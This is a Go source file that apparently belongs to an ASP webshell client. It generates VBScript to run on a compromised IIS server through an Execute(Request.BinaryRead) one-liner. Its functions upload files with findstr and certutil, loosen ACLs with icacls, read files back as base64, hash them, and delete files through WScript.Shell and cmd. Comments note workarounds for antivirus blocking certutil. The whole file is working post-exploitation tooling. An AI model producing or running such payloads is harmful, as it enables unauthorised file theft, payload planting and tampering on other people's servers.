package fileops

import (
	"fmt"
	"strconv"
	"strings"
)

// 本文件对等 Java util/AspUtils.java：ASP（VBScript，Execute(Request.BinaryRead) 上下文）
// 的内联脚本工具集。
//
// 约束（都是 Java 版踩出来的坑，照搬）：
//   - 服务端是单条 Execute/Eval，**不能定义 Function/Sub**（parser 500）：所有 helper 内联；
//   - 单行冒号 + `On Error Resume Next` 有 pending error 时会静默吞掉同物理行剩余语句 →
//     必须用多行块形式；
//   - 中文路径不能放进字符串字面量（源码 codepage 不定）→ `ChrW()` 表达式重建；
//   - base64 拼接按 chunk 64KB 多段累加（段太小会让 VBScript 字符串复制超线性，见 concatB64Lines）。

// vbsString 把任意字符串转成 VBScript 表达式（ASCII 段字面量 + ChrW 交替），
// 对等 AspUtils.toVbsStringExpr。
func vbsString(s string) string {
	if s == "" {
		return `""`
	}
	var expr strings.Builder
	var cur strings.Builder
	for _, r := range s {
		if r < 0x80 {
			cur.WriteRune(r)
			continue
		}
		if cur.Len() > 0 {
			if expr.Len() > 0 {
				expr.WriteString(" & ")
			}
			expr.WriteString(`"`)
			expr.WriteString(cur.String())
			expr.WriteString(`"`)
			cur.Reset()
		}
		if expr.Len() > 0 {
			expr.WriteString(" & ")
		}
		fmt.Fprintf(&expr, "ChrW(%d)", r)
	}
	if cur.Len() > 0 {
		if expr.Len() > 0 {
			expr.WriteString(" & ")
		}
		expr.WriteString(`"`)
		expr.WriteString(cur.String())
		expr.WriteString(`"`)
	}
	if expr.Len() == 0 {
		return `""`
	}
	return expr.String()
}

// aspPrelude 是 ASP 多行块脚本统一的头部（对等 UploadService/FileManageService 的 prelude）。
func aspPrelude() string {
	return "Response.CodePage = 936\n" +
		"Response.Charset = \"GB2312\"\n" +
		"Dim sh, e, cmd, redir, out, errText, failMsg, rc, sz, total, q, ok\n"
}

// wrapB64 把 base64 切成固定宽度行，交给 findstr 写入时避免单行超过 cmd/findstr 的限制。
func wrapB64(s string, width int) []string {
	if s == "" {
		return nil
	}
	lines := make([]string, 0, (len(s)+width-1)/width)
	for len(s) > width {
		lines = append(lines, s[:width])
		s = s[width:]
	}
	return append(lines, s)
}

// aspWriteFileChunkScript 用 MSXML 在 ASP 进程内解码 base64，再用 ADODB.Stream
// 直接把二进制写入/追加到目标文件，不再启动 cmd/findstr/certutil。
// 目标机上 360 等防护常拦截或挂起 certutil（LOLBin），导致整个上传请求卡到超时；
// 纯进程内写盘既快又不会触发子进程行为规则。appendMode=true 时在已有文件后追加；
// noOverwrite=true 且文件已存在时回执 EXISTS。成功回执 OK:<文件字节数>。
func aspWriteFileChunkScript(pathExpr, encodedContent string, appendMode, noOverwrite bool) string {
	var s strings.Builder
	s.WriteString("Response.CodePage = 936\n")
	s.WriteString("Response.Charset = \"GB2312\"\n")
	s.WriteString("Dim xp, xb, xdoc, xnode, xst, xfso, xn, xm\n")
	s.WriteString("xm = \"\"\n")
	s.WriteString("xp = Replace(" + pathExpr + ", \"/\", \"\\\")\n")
	lines := wrapB64(encodedContent, 4000)
	if len(lines) == 0 {
		s.WriteString("xb = \"\"\n")
	} else {
		s.WriteString("xb = \"" + lines[0] + "\"\n")
		for _, line := range lines[1:] {
			s.WriteString("xb = xb & \"" + line + "\"\n")
		}
	}
	s.WriteString("On Error Resume Next\n")
	s.WriteString("Set xfso = CreateObject(\"Scripting.FileSystemObject\")\n")
	s.WriteString("If Err.Number <> 0 Then xm = \"fso:\" & Err.Description\n")
	if noOverwrite {
		s.WriteString("If xm = \"\" Then\n")
		s.WriteString("  If xfso.FileExists(xp) Then xm = \"EXISTS\"\n")
		s.WriteString("End If\n")
	}
	s.WriteString("If xm = \"\" Then\n")
	s.WriteString("  Set xdoc = CreateObject(\"MSXML2.DOMDocument\")\n")
	s.WriteString("  If Err.Number <> 0 Then xm = \"msxml:\" & Err.Description\n")
	s.WriteString("End If\n")
	s.WriteString("If xm = \"\" Then\n")
	s.WriteString("  Set xnode = xdoc.createElement(\"b\")\n")
	s.WriteString("  If Err.Number <> 0 Then xm = \"element:\" & Err.Description\n")
	s.WriteString("End If\n")
	s.WriteString("If xm = \"\" Then\n")
	s.WriteString("  xnode.dataType = \"bin.base64\"\n")
	s.WriteString("  xnode.text = xb\n")
	s.WriteString("  If Err.Number <> 0 Then xm = \"base64:\" & Err.Description\n")
	s.WriteString("End If\n")
	s.WriteString("If xm = \"\" Then\n")
	s.WriteString("  Set xst = CreateObject(\"ADODB.Stream\")\n")
	s.WriteString("  If Err.Number <> 0 Then xm = \"stream:\" & Err.Description\n")
	s.WriteString("End If\n")
	s.WriteString("If xm = \"\" Then\n")
	s.WriteString("  xst.Type = 1\n")
	s.WriteString("  xst.Open\n")
	s.WriteString("  If Err.Number <> 0 Then xm = \"open:\" & Err.Description\n")
	s.WriteString("End If\n")
	if appendMode {
		s.WriteString("If xm = \"\" Then\n")
		s.WriteString("  If xfso.FileExists(xp) Then\n")
		s.WriteString("    xst.LoadFromFile xp\n")
		s.WriteString("    If Err.Number <> 0 Then\n")
		s.WriteString("      xm = \"load:\" & Err.Description\n")
		s.WriteString("    Else\n")
		s.WriteString("      xst.Position = xst.Size\n")
		s.WriteString("      If Err.Number <> 0 Then xm = \"seek:\" & Err.Description\n")
		s.WriteString("    End If\n")
		s.WriteString("  End If\n")
		s.WriteString("End If\n")
	}
	s.WriteString("If xm = \"\" Then\n")
	s.WriteString("  xst.Write xnode.nodeTypedValue\n")
	s.WriteString("  If Err.Number <> 0 Then xm = \"write:\" & Err.Description\n")
	s.WriteString("End If\n")
	s.WriteString("If xm = \"\" Then\n")
	s.WriteString("  xst.SaveToFile xp, 2\n")
	s.WriteString("  If Err.Number <> 0 Then\n")
	s.WriteString("    xm = \"save:\" & Err.Description\n")
	s.WriteString("  Else\n")
	s.WriteString("    xn = xst.Size\n")
	s.WriteString("  End If\n")
	s.WriteString("End If\n")
	s.WriteString("On Error Resume Next\n")
	s.WriteString("xst.Close\n")
	s.WriteString("On Error Goto 0\n")
	s.WriteString("If xm = \"EXISTS\" Then\n")
	s.WriteString("  Response.Write \"EXISTS\"\n")
	s.WriteString("ElseIf xm = \"\" Then\n")
	s.WriteString("  Response.Write \"OK:\" & xn\n")
	s.WriteString("Else\n")
	s.WriteString("  Response.Write \"FAIL: \" & xm\n")
	s.WriteString("End If\n")
	return s.String()
}

// aspFindstrWriteScript 把 base64 文本通过 findstr 的 stdin 落成 .b64 文件。
//
// 目标环境里 FSO/ADODB 写出的文件对 IIS 应用池不可读（实测 ADODB SaveToFile 成功后
// type/icacls/del 全部 Access denied），但 WScript.Shell 启动的 cmd 子进程写出的文件
// 可读、可执行、可删除。因此上传改为：cmd/findstr 写 base64 文本 ->
// certutil -decode 生成最终文件。appendMode=false 用于第一块（截断），true 用于追加。
func aspFindstrWriteScript(pathExpr, encodedContent string, appendMode bool) string {
	redir := ">"
	if appendMode {
		redir = ">>"
	}
	var s strings.Builder
	s.WriteString("ok = False\n")
	s.WriteString("failMsg = \"\"\n")
	s.WriteString("On Error Resume Next\n")
	s.WriteString("Set sh = CreateObject(\"WScript.Shell\")\n")
	s.WriteString("If Err.Number = 0 Then\n")
	s.WriteString("  redir = \"" + redir + "\"\n")
	s.WriteString("  cmd = \"cmd /c findstr \" & Chr(34) & \"^\" & Chr(34) & \" \" & redir & \" \" & Chr(34) & " + pathExpr + " & Chr(34)\n")
	s.WriteString("  Set e = sh.Exec(cmd)\n")
	s.WriteString("  If Err.Number = 0 Then\n")
	for _, line := range wrapB64(encodedContent, 8000) {
		s.WriteString("    e.StdIn.WriteLine \"" + line + "\"\n")
	}
	s.WriteString("    e.StdIn.Close\n")
	s.WriteString("    out = e.StdOut.ReadAll()\n")
	s.WriteString("    errText = e.StdErr.ReadAll()\n")
	s.WriteString("    If Err.Number = 0 And errText = \"\" Then ok = True\n")
	s.WriteString("  End If\n")
	s.WriteString("End If\n")
	s.WriteString("If Not ok Then failMsg = \"findstr: \" & errText & \" \" & Err.Description\n")
	s.WriteString("On Error Goto 0\n")
	s.WriteString("If ok Then\n")
	s.WriteString("  Response.Write \"OK\"\n")
	s.WriteString("Else\n")
	s.WriteString("  Response.Write \"FAIL: \" & failMsg\n")
	s.WriteString("End If\n")
	return s.String()
}

// aspDecodeBase64Script 在 cmd 侧用 certutil -decode 把 .b64 解成最终文件，再删掉 .b64。
// 最终文件由 certutil/cmd 创建，应用池可读/可执行；大小通过 `for %A ... %~zA` 取回，
// 不依赖 FSO（FSO 以 IUSR 身份运行，读不到应用池写在 Temp 的文件）。
func aspDecodeBase64Script(finalExpr, b64Expr string) string {
	var s strings.Builder
	s.WriteString("ok = False\n")
	s.WriteString("failMsg = \"\"\n")
	s.WriteString("total = 0\n")
	s.WriteString("On Error Resume Next\n")
	s.WriteString("Set sh = CreateObject(\"WScript.Shell\")\n")
	s.WriteString("If Err.Number = 0 Then\n")
	s.WriteString("  q = Chr(34)\n")
	s.WriteString("  rc = sh.Run(\"cmd /c certutil -f -decode \" & q & " + b64Expr + " & q & \" \" & q & " + finalExpr + " & q & \" >nul 2>&1\", 0, True)\n")
	s.WriteString("  If Err.Number = 0 And rc = 0 Then\n")
	// del 会把正斜杠当参数分隔符：C:/Windows/Temp/x.b64 可能被当成 /Windows/Temp/x.b64
	// 这类开关，rc=0 但文件没删。这里在 VBScript 侧统一换成反斜杠再删。
	s.WriteString("    rc = sh.Run(\"cmd /c del /f /q \" & q & Replace(" + b64Expr + ", \"/\", \"\\\") & q, 0, True)\n")
	// cmd/certutil 以应用池身份写文件，而 ASP 内建 FSO/ADODB 以 IUSR 身份运行，
	// 继承 ACL 常常不含 IUSR 的读权限，导致上传后读文件/下载全部失败。
	// 用 SID 授权（中文系统组名不可靠），失败不影响上传结果。
	s.WriteString("    rc = sh.Run(\"cmd /c icacls \" & q & Replace(" + finalExpr + ", \"/\", \"\\\") & q & \" /grant *S-1-5-17:(R) *S-1-5-32-568:(R) >nul 2>&1\", 0, True)\n")
	s.WriteString("    Err.Clear\n")
	s.WriteString("    Set e = sh.Exec(\"cmd /c for %A in (\" & q & " + finalExpr + " & q & \") do @echo %~zA\")\n")
	s.WriteString("    sz = Trim(e.StdOut.ReadAll())\n")
	s.WriteString("    If Err.Number = 0 And IsNumeric(sz) Then\n")
	s.WriteString("      total = CLng(sz)\n")
	s.WriteString("      ok = True\n")
	s.WriteString("    Else\n")
	s.WriteString("      failMsg = \"size: \" & sz\n")
	s.WriteString("    End If\n")
	s.WriteString("  Else\n")
	s.WriteString("    failMsg = \"certutil rc=\" & rc\n")
	s.WriteString("  End If\n")
	s.WriteString("End If\n")
	s.WriteString("If Not ok Then failMsg = \"decode: \" & failMsg & \" \" & Err.Description\n")
	s.WriteString("On Error Goto 0\n")
	s.WriteString("If ok Then\n")
	s.WriteString("  Response.Write \"OK:\" & total\n")
	s.WriteString("Else\n")
	s.WriteString("  Response.Write \"FAIL: \" & failMsg\n")
	s.WriteString("End If\n")
	return s.String()
}

// vbsCmdPath 把路径表达式包成 cmd 兼容形式：del/copy/certutil 把正斜杠当开关，
// 统一在目标端换成反斜杠（等价于 aspDecodeBase64Script 里的 Replace 处理）。
func vbsCmdPath(expr string) string {
	return `Replace(` + expr + `, "/", "\")`
}

// aspMergePartsScript 并行上传的合并脚本：copy /b 拼接各区间 .b64 文本，
// 一次性 certutil -decode 成最终文件，然后删除临时文件并回传真实大小。
// parts 是各 worker 的 .pNN.b64 路径（区间按 3 字节对齐，base64 可直接拼接）。
func aspMergePartsScript(finalExpr string, parts []string) string {
	dest := finalExpr + ` & ".merge.b64"`
	destExpr := dest // VBScript 字符串表达式
	var mergePaths []string
	for _, p := range parts {
		mergePaths = append(mergePaths, `q & `+vbsCmdPath(vbsString(p))+` & q`)
	}
	copyCmd := strings.Join(mergePaths, ` & "+" & `)

	var delPaths []string
	delPaths = append(delPaths, `q & `+vbsCmdPath(destExpr)+` & q`)
	for _, p := range parts {
		delPaths = append(delPaths, `q & `+vbsCmdPath(vbsString(p))+` & q`)
	}
	delCmd := strings.Join(delPaths, ` & " " & `)

	var b strings.Builder
	b.WriteString("ok = False\n")
	b.WriteString("failMsg = \"\"\n")
	b.WriteString("total = 0\n")
	b.WriteString("On Error Resume Next\n")
	b.WriteString("Set sh = CreateObject(\"WScript.Shell\")\n")
	b.WriteString("If Err.Number = 0 Then\n")
	b.WriteString("  q = Chr(34)\n")
	b.WriteString("  rc = sh.Run(\"cmd /c copy /b /y \" & " + copyCmd + " & \" \" & q & " + vbsCmdPath(destExpr) + " & q & \" >nul 2>&1\", 0, True)\n")
	b.WriteString("  If Err.Number = 0 And rc = 0 Then\n")
	b.WriteString("    rc = sh.Run(\"cmd /c certutil -f -decode \" & q & " + vbsCmdPath(destExpr) + " & q & \" \" & q & " + vbsCmdPath(finalExpr) + " & q & \" >nul 2>&1\", 0, True)\n")
	b.WriteString("    If Err.Number = 0 And rc = 0 Then\n")
	b.WriteString("      rc = sh.Run(\"cmd /c icacls \" & q & " + vbsCmdPath(finalExpr) + " & q & \" /grant *S-1-5-17:(R) *S-1-5-32-568:(R) >nul 2>&1\", 0, True)\n")
	b.WriteString("      Err.Clear\n")
	b.WriteString("      Set e = sh.Exec(\"cmd /c for %A in (\" & q & " + vbsCmdPath(finalExpr) + " & q & \") do @echo %~zA\")\n")
	b.WriteString("      sz = Trim(e.StdOut.ReadAll())\n")
	b.WriteString("      If Err.Number = 0 And IsNumeric(sz) Then\n")
	b.WriteString("        total = CLng(sz)\n")
	b.WriteString("        ok = True\n")
	b.WriteString("      Else\n")
	b.WriteString("        failMsg = \"size: \" & sz\n")
	b.WriteString("      End If\n")
	b.WriteString("      rc = sh.Run(\"cmd /c del /f /q \" & " + delCmd + " & \" >nul 2>&1\", 0, True)\n")
	b.WriteString("    Else\n")
	b.WriteString("      failMsg = \"certutil rc=\" & rc\n")
	b.WriteString("    End If\n")
	b.WriteString("  Else\n")
	b.WriteString("    failMsg = \"copy rc=\" & rc\n")
	b.WriteString("  End If\n")
	b.WriteString("End If\n")
	b.WriteString("If Not ok Then failMsg = \"merge: \" & failMsg & \" \" & Err.Description\n")
	b.WriteString("On Error Goto 0\n")
	b.WriteString("If ok Then\n")
	b.WriteString("  Response.Write \"OK:\" & total\n")
	b.WriteString("Else\n")
	b.WriteString("  Response.Write \"FAIL: \" & failMsg\n")
	b.WriteString("End If\n")
	return b.String()
}

// aspHashFileScript 用目标自带 certutil 计算文件 SHA-256，stdout 由壳回传。
func aspHashFileScript(pathExpr string) string {
	var b strings.Builder
	b.WriteString("On Error Resume Next\n")
	b.WriteString("Set sh = CreateObject(\"WScript.Shell\")\n")
	b.WriteString("Set e = sh.Exec(\"cmd /c certutil -hashfile \" & Chr(34) & Replace(" + pathExpr + ", \"/\", \"\\\") & Chr(34) & \" SHA256\")\n")
	b.WriteString("Response.Write e.StdOut.ReadAll()\n")
	b.WriteString("On Error Goto 0\n")
	return b.String()
}

// aspMergeBinaryPartsScript 合并原生 bulk 上传的二进制分块：
// copy /b 直接拼接（无 certutil），分块多时先每 40 个拼成组文件再拼最终文件。
// 脚本不删分块：调用方统一用通配符清理（base 前缀），避免命令行过长。
func aspMergeBinaryPartsScript(finalExpr, base string, parts []string) string {
	const maxPer = 60
	var copyStmts []string
	addCopy := func(paths []string, destExpr string) {
		elems := make([]string, 0, len(paths))
		for _, p := range paths {
			elems = append(elems, "q & "+vbsCmdPath(vbsString(p))+" & q")
		}
		joined := strings.Join(elems, ` & "+" & `)
		copyStmts = append(copyStmts,
			"  rc = sh.Run(\"cmd /c copy /b /y \" & "+joined+" & \" \" & q & "+vbsCmdPath(destExpr)+" & q & \" >nul 2>&1\", 0, True)\n"+
				"  If Err.Number <> 0 Or rc <> 0 Then copyOK = False\n"+
				"  Err.Clear\n")
	}
	if len(parts) <= maxPer {
		addCopy(parts, finalExpr)
	} else {
		groups := make([]string, 0, (len(parts)+maxPer-1)/maxPer)
		for i := 0; i < len(parts); i += maxPer {
			end := i + maxPer
			if end > len(parts) {
				end = len(parts)
			}
			// 组文件名与分块同前缀（<base>g<N>.bin），便于一条通配符命令清理。
			gpath := base + "g" + strconv.Itoa(len(groups)) + ".bin"
			addCopy(parts[i:end], vbsString(gpath))
			groups = append(groups, gpath)
		}
		addCopy(groups, finalExpr)
	}

	var b strings.Builder
	b.WriteString("ok = False\n")
	b.WriteString("copyOK = True\n")
	b.WriteString("failMsg = \"\"\n")
	b.WriteString("total = 0\n")
	b.WriteString("On Error Resume Next\n")
	b.WriteString("Set sh = CreateObject(\"WScript.Shell\")\n")
	b.WriteString("If Err.Number = 0 Then\n")
	b.WriteString("  q = Chr(34)\n")
	for _, st := range copyStmts {
		b.WriteString(st)
	}
	b.WriteString("  If copyOK Then\n")
	b.WriteString("    rc = sh.Run(\"cmd /c icacls \" & q & " + vbsCmdPath(finalExpr) + " & q & \" /grant *S-1-5-17:(R) *S-1-5-32-568:(R) >nul 2>&1\", 0, True)\n")
	b.WriteString("    Err.Clear\n")
	b.WriteString("    Set e = sh.Exec(\"cmd /c for %A in (\" & q & " + vbsCmdPath(finalExpr) + " & q & \") do @echo %~zA\")\n")
	b.WriteString("    sz = Trim(e.StdOut.ReadAll())\n")
	b.WriteString("    If Err.Number = 0 And IsNumeric(sz) Then\n")
	b.WriteString("      total = CLng(sz)\n")
	b.WriteString("      ok = True\n")
	b.WriteString("    Else\n")
	b.WriteString("      failMsg = \"size: \" & sz\n")
	b.WriteString("    End If\n")
	b.WriteString("  Else\n")
	b.WriteString("    failMsg = \"copy failed\"\n")
	b.WriteString("  End If\n")
	b.WriteString("End If\n")
	b.WriteString("If Not ok Then failMsg = \"merge: \" & failMsg & \" \" & Err.Description\n")
	b.WriteString("On Error Goto 0\n")
	b.WriteString("If ok Then\n")
	b.WriteString("  Response.Write \"OK:\" & total\n")
	b.WriteString("Else\n")
	b.WriteString("  Response.Write \"FAIL: \" & failMsg\n")
	b.WriteString("End If\n")
	return b.String()
}

// aspDeleteWildcardScript 用一条 cmd 删除通配符匹配的临时文件（并行上传回滚用）。
func aspDeleteWildcardScript(patternExpr string) string {
	var b strings.Builder
	b.WriteString("On Error Resume Next\n")
	b.WriteString("Set sh = CreateObject(\"WScript.Shell\")\n")
	b.WriteString("If Err.Number = 0 Then\n")
	b.WriteString("  q = Chr(34)\n")
	b.WriteString("  rc = sh.Run(\"cmd /c del /f /q \" & q & " + vbsCmdPath(patternExpr) + " & q & \" >nul 2>&1\", 0, True)\n")
	b.WriteString("End If\n")
	b.WriteString("On Error Goto 0\n")
	return b.String()
}

// aspReadBase64Expr 生成"整读文件 → base64 输出"的内联脚本，对等 AspUtils.readBinaryBase64Expr。
func aspReadBase64Expr(pathExpr string) string {
	return aspReadExpr(pathExpr, 0, false)
}

// aspReadHeadBase64Expr 生成"读前 maxBytes 字节 → base64 输出"，对等 readBinaryHeadBase64Expr。
func aspReadHeadBase64Expr(pathExpr string, maxBytes int) string {
	return aspReadExpr(pathExpr, maxBytes, false)
}

// aspReadTailBase64Expr 生成"读文件末尾 maxBytes 字节 → base64 输出"（实时输出用）。
func aspReadTailBase64Expr(pathExpr string, maxBytes int) string {
	return aspReadExpr(pathExpr, maxBytes, true)
}

func aspReadExpr(pathExpr string, maxBytes int, tail bool) string {
	var s strings.Builder
	s.WriteString("Response.CodePage = 936\n")
	s.WriteString("Response.Charset = \"GB2312\"\n")
	s.WriteString("Dim fso, parent, pf, sp, leaf, stm, bytes, msxml, mxn, ok\n")
	s.WriteString("ok = False\n")
	s.WriteString("On Error Resume Next\n")
	s.WriteString("Set fso = CreateObject(\"Scripting.FileSystemObject\")\n")
	s.WriteString("If Err.Number = 0 Then\n")
	s.WriteString("  If fso.FileExists(" + pathExpr + ") Then\n")
	s.WriteString("    parent = fso.GetParentFolderName(" + pathExpr + ")\n")
	s.WriteString("    leaf = fso.GetFileName(" + pathExpr + ")\n")
	s.WriteString("    sp = " + pathExpr + "\n")
	s.WriteString("    If Len(parent) > 0 Then\n")
	s.WriteString("      Set pf = fso.GetFolder(parent)\n")
	s.WriteString("      If Err.Number = 0 Then\n")
	s.WriteString("        If Len(pf.ShortPath) > 0 Then sp = pf.ShortPath & \"\\\" & leaf\n")
	s.WriteString("      Else\n")
	s.WriteString("        Err.Clear\n")
	s.WriteString("      End If\n")
	s.WriteString("    End If\n")
	s.WriteString("    Set stm = CreateObject(\"ADODB.Stream\")\n")
	s.WriteString("    If Err.Number = 0 Then\n")
	s.WriteString("      stm.Type = 1\n")
	s.WriteString("      stm.Open\n")
	s.WriteString("      If Err.Number = 0 Then\n")
	s.WriteString("        stm.LoadFromFile sp\n")
	s.WriteString("        If Err.Number = 0 Then\n")
	if maxBytes > 0 && tail {
		s.WriteString(fmt.Sprintf("          If %d < stm.Size Then\n", maxBytes))
		s.WriteString(fmt.Sprintf("            stm.Position = stm.Size - %d\n", maxBytes))
		s.WriteString("          Else\n")
		s.WriteString("            stm.Position = 0\n")
		s.WriteString("          End If\n")
		s.WriteString("          bytes = stm.Read\n")
	} else if maxBytes > 0 {
		s.WriteString(fmt.Sprintf("          If %d < stm.Size Then\n", maxBytes))
		s.WriteString(fmt.Sprintf("            bytes = stm.Read(%d)\n", maxBytes))
		s.WriteString("          Else\n")
		s.WriteString("            bytes = stm.Read\n")
		s.WriteString("          End If\n")
	} else {
		s.WriteString("          bytes = stm.Read\n")
	}
	s.WriteString("          stm.Close\n")
	s.WriteString("          If Err.Number = 0 Then ok = True\n")
	s.WriteString("        End If\n")
	s.WriteString("      End If\n")
	s.WriteString("    End If\n")
	s.WriteString("  End If\n")
	s.WriteString("End If\n")
	s.WriteString("On Error Goto 0\n")
	s.WriteString("If Not ok Then\n")
	s.WriteString("  Response.Write \"ERR:READ_FAIL\"\n")
	s.WriteString("Else\n")
	s.WriteString("  Set msxml = CreateObject(\"MSXML2.DOMDocument\")\n")
	s.WriteString("  Set mxn = msxml.CreateElement(\"b\")\n")
	s.WriteString("  mxn.dataType = \"bin.base64\"\n")
	s.WriteString("  mxn.nodeTypedValue = bytes\n")
	s.WriteString("  Response.Write mxn.Text\n")
	s.WriteString("End If")
	return s.String()
}

// aspDeleteScript 生成删除脚本：先 cmd del/rd（应用池身份，能删上传/系统命令写出的
// 文件），再 FSO 兜底（IUSR 身份，能删 ASP 页面自己创建的文件）。只用其中一种身份
// 都会漏：cmd 写出的文件 IUSR 读不到也删不掉，FSO 写出的文件应用池可能没有权限。
// report=false 用于回滚/清理（静默），true 用于用户操作（输出 OK/FAIL: 供解析）。
func aspDeleteScript(pathExpr string, isDir, report bool) string {
	delCmd, existsExpr := "del /f /q ", "fso.FileExists("+pathExpr+")"
	if isDir {
		delCmd, existsExpr = "rd /s /q ", "fso.FolderExists("+pathExpr+")"
	}
	var s strings.Builder
	s.WriteString("Response.CodePage = 936\n")
	s.WriteString("Response.Charset = \"GB2312\"\n")
	s.WriteString("Dim fso, sh, q, rc, ok\n")
	s.WriteString("ok = False\n")
	s.WriteString("On Error Resume Next\n")
	s.WriteString("Set fso = CreateObject(\"Scripting.FileSystemObject\")\n")
	s.WriteString("Set sh = CreateObject(\"WScript.Shell\")\n")
	s.WriteString("If Err.Number = 0 Then\n")
	s.WriteString("  q = Chr(34)\n")
	// del/rd 会把正斜杠当开关，路径统一换成反斜杠再交给 cmd。
	s.WriteString("  rc = sh.Run(\"cmd /c " + delCmd + "\" & q & Replace(" + pathExpr + ", \"/\", \"\\\") & q & \" >nul 2>&1\", 0, True)\n")
	if isDir {
		s.WriteString("  If fso.FolderExists(" + pathExpr + ") Then fso.DeleteFolder " + pathExpr + ", True\n")
	} else {
		s.WriteString("  If fso.FileExists(" + pathExpr + ") Then fso.DeleteFile " + pathExpr + ", True\n")
	}
	s.WriteString("  Err.Clear\n")
	// `if exist` 由应用池执行，能看见 cmd 侧写出的文件；FSO 再补一层 IUSR 视角。
	s.WriteString("  rc = sh.Run(\"cmd /c if exist \" & q & Replace(" + pathExpr + ", \"/\", \"\\\") & q & \" (exit /b 1) else (exit /b 0)\", 0, True)\n")
	s.WriteString("  If Err.Number = 0 And rc = 0 And Not " + existsExpr + " Then ok = True\n")
	s.WriteString("End If\n")
	s.WriteString("On Error Goto 0\n")
	if report {
		s.WriteString("If ok Then\n")
		s.WriteString("  Response.Write \"OK\"\n")
		s.WriteString("Else\n")
		s.WriteString("  Response.Write \"FAIL: 文件/目录仍存在或删除被拒绝\"\n")
		s.WriteString("End If\n")
	}
	return s.String()
}
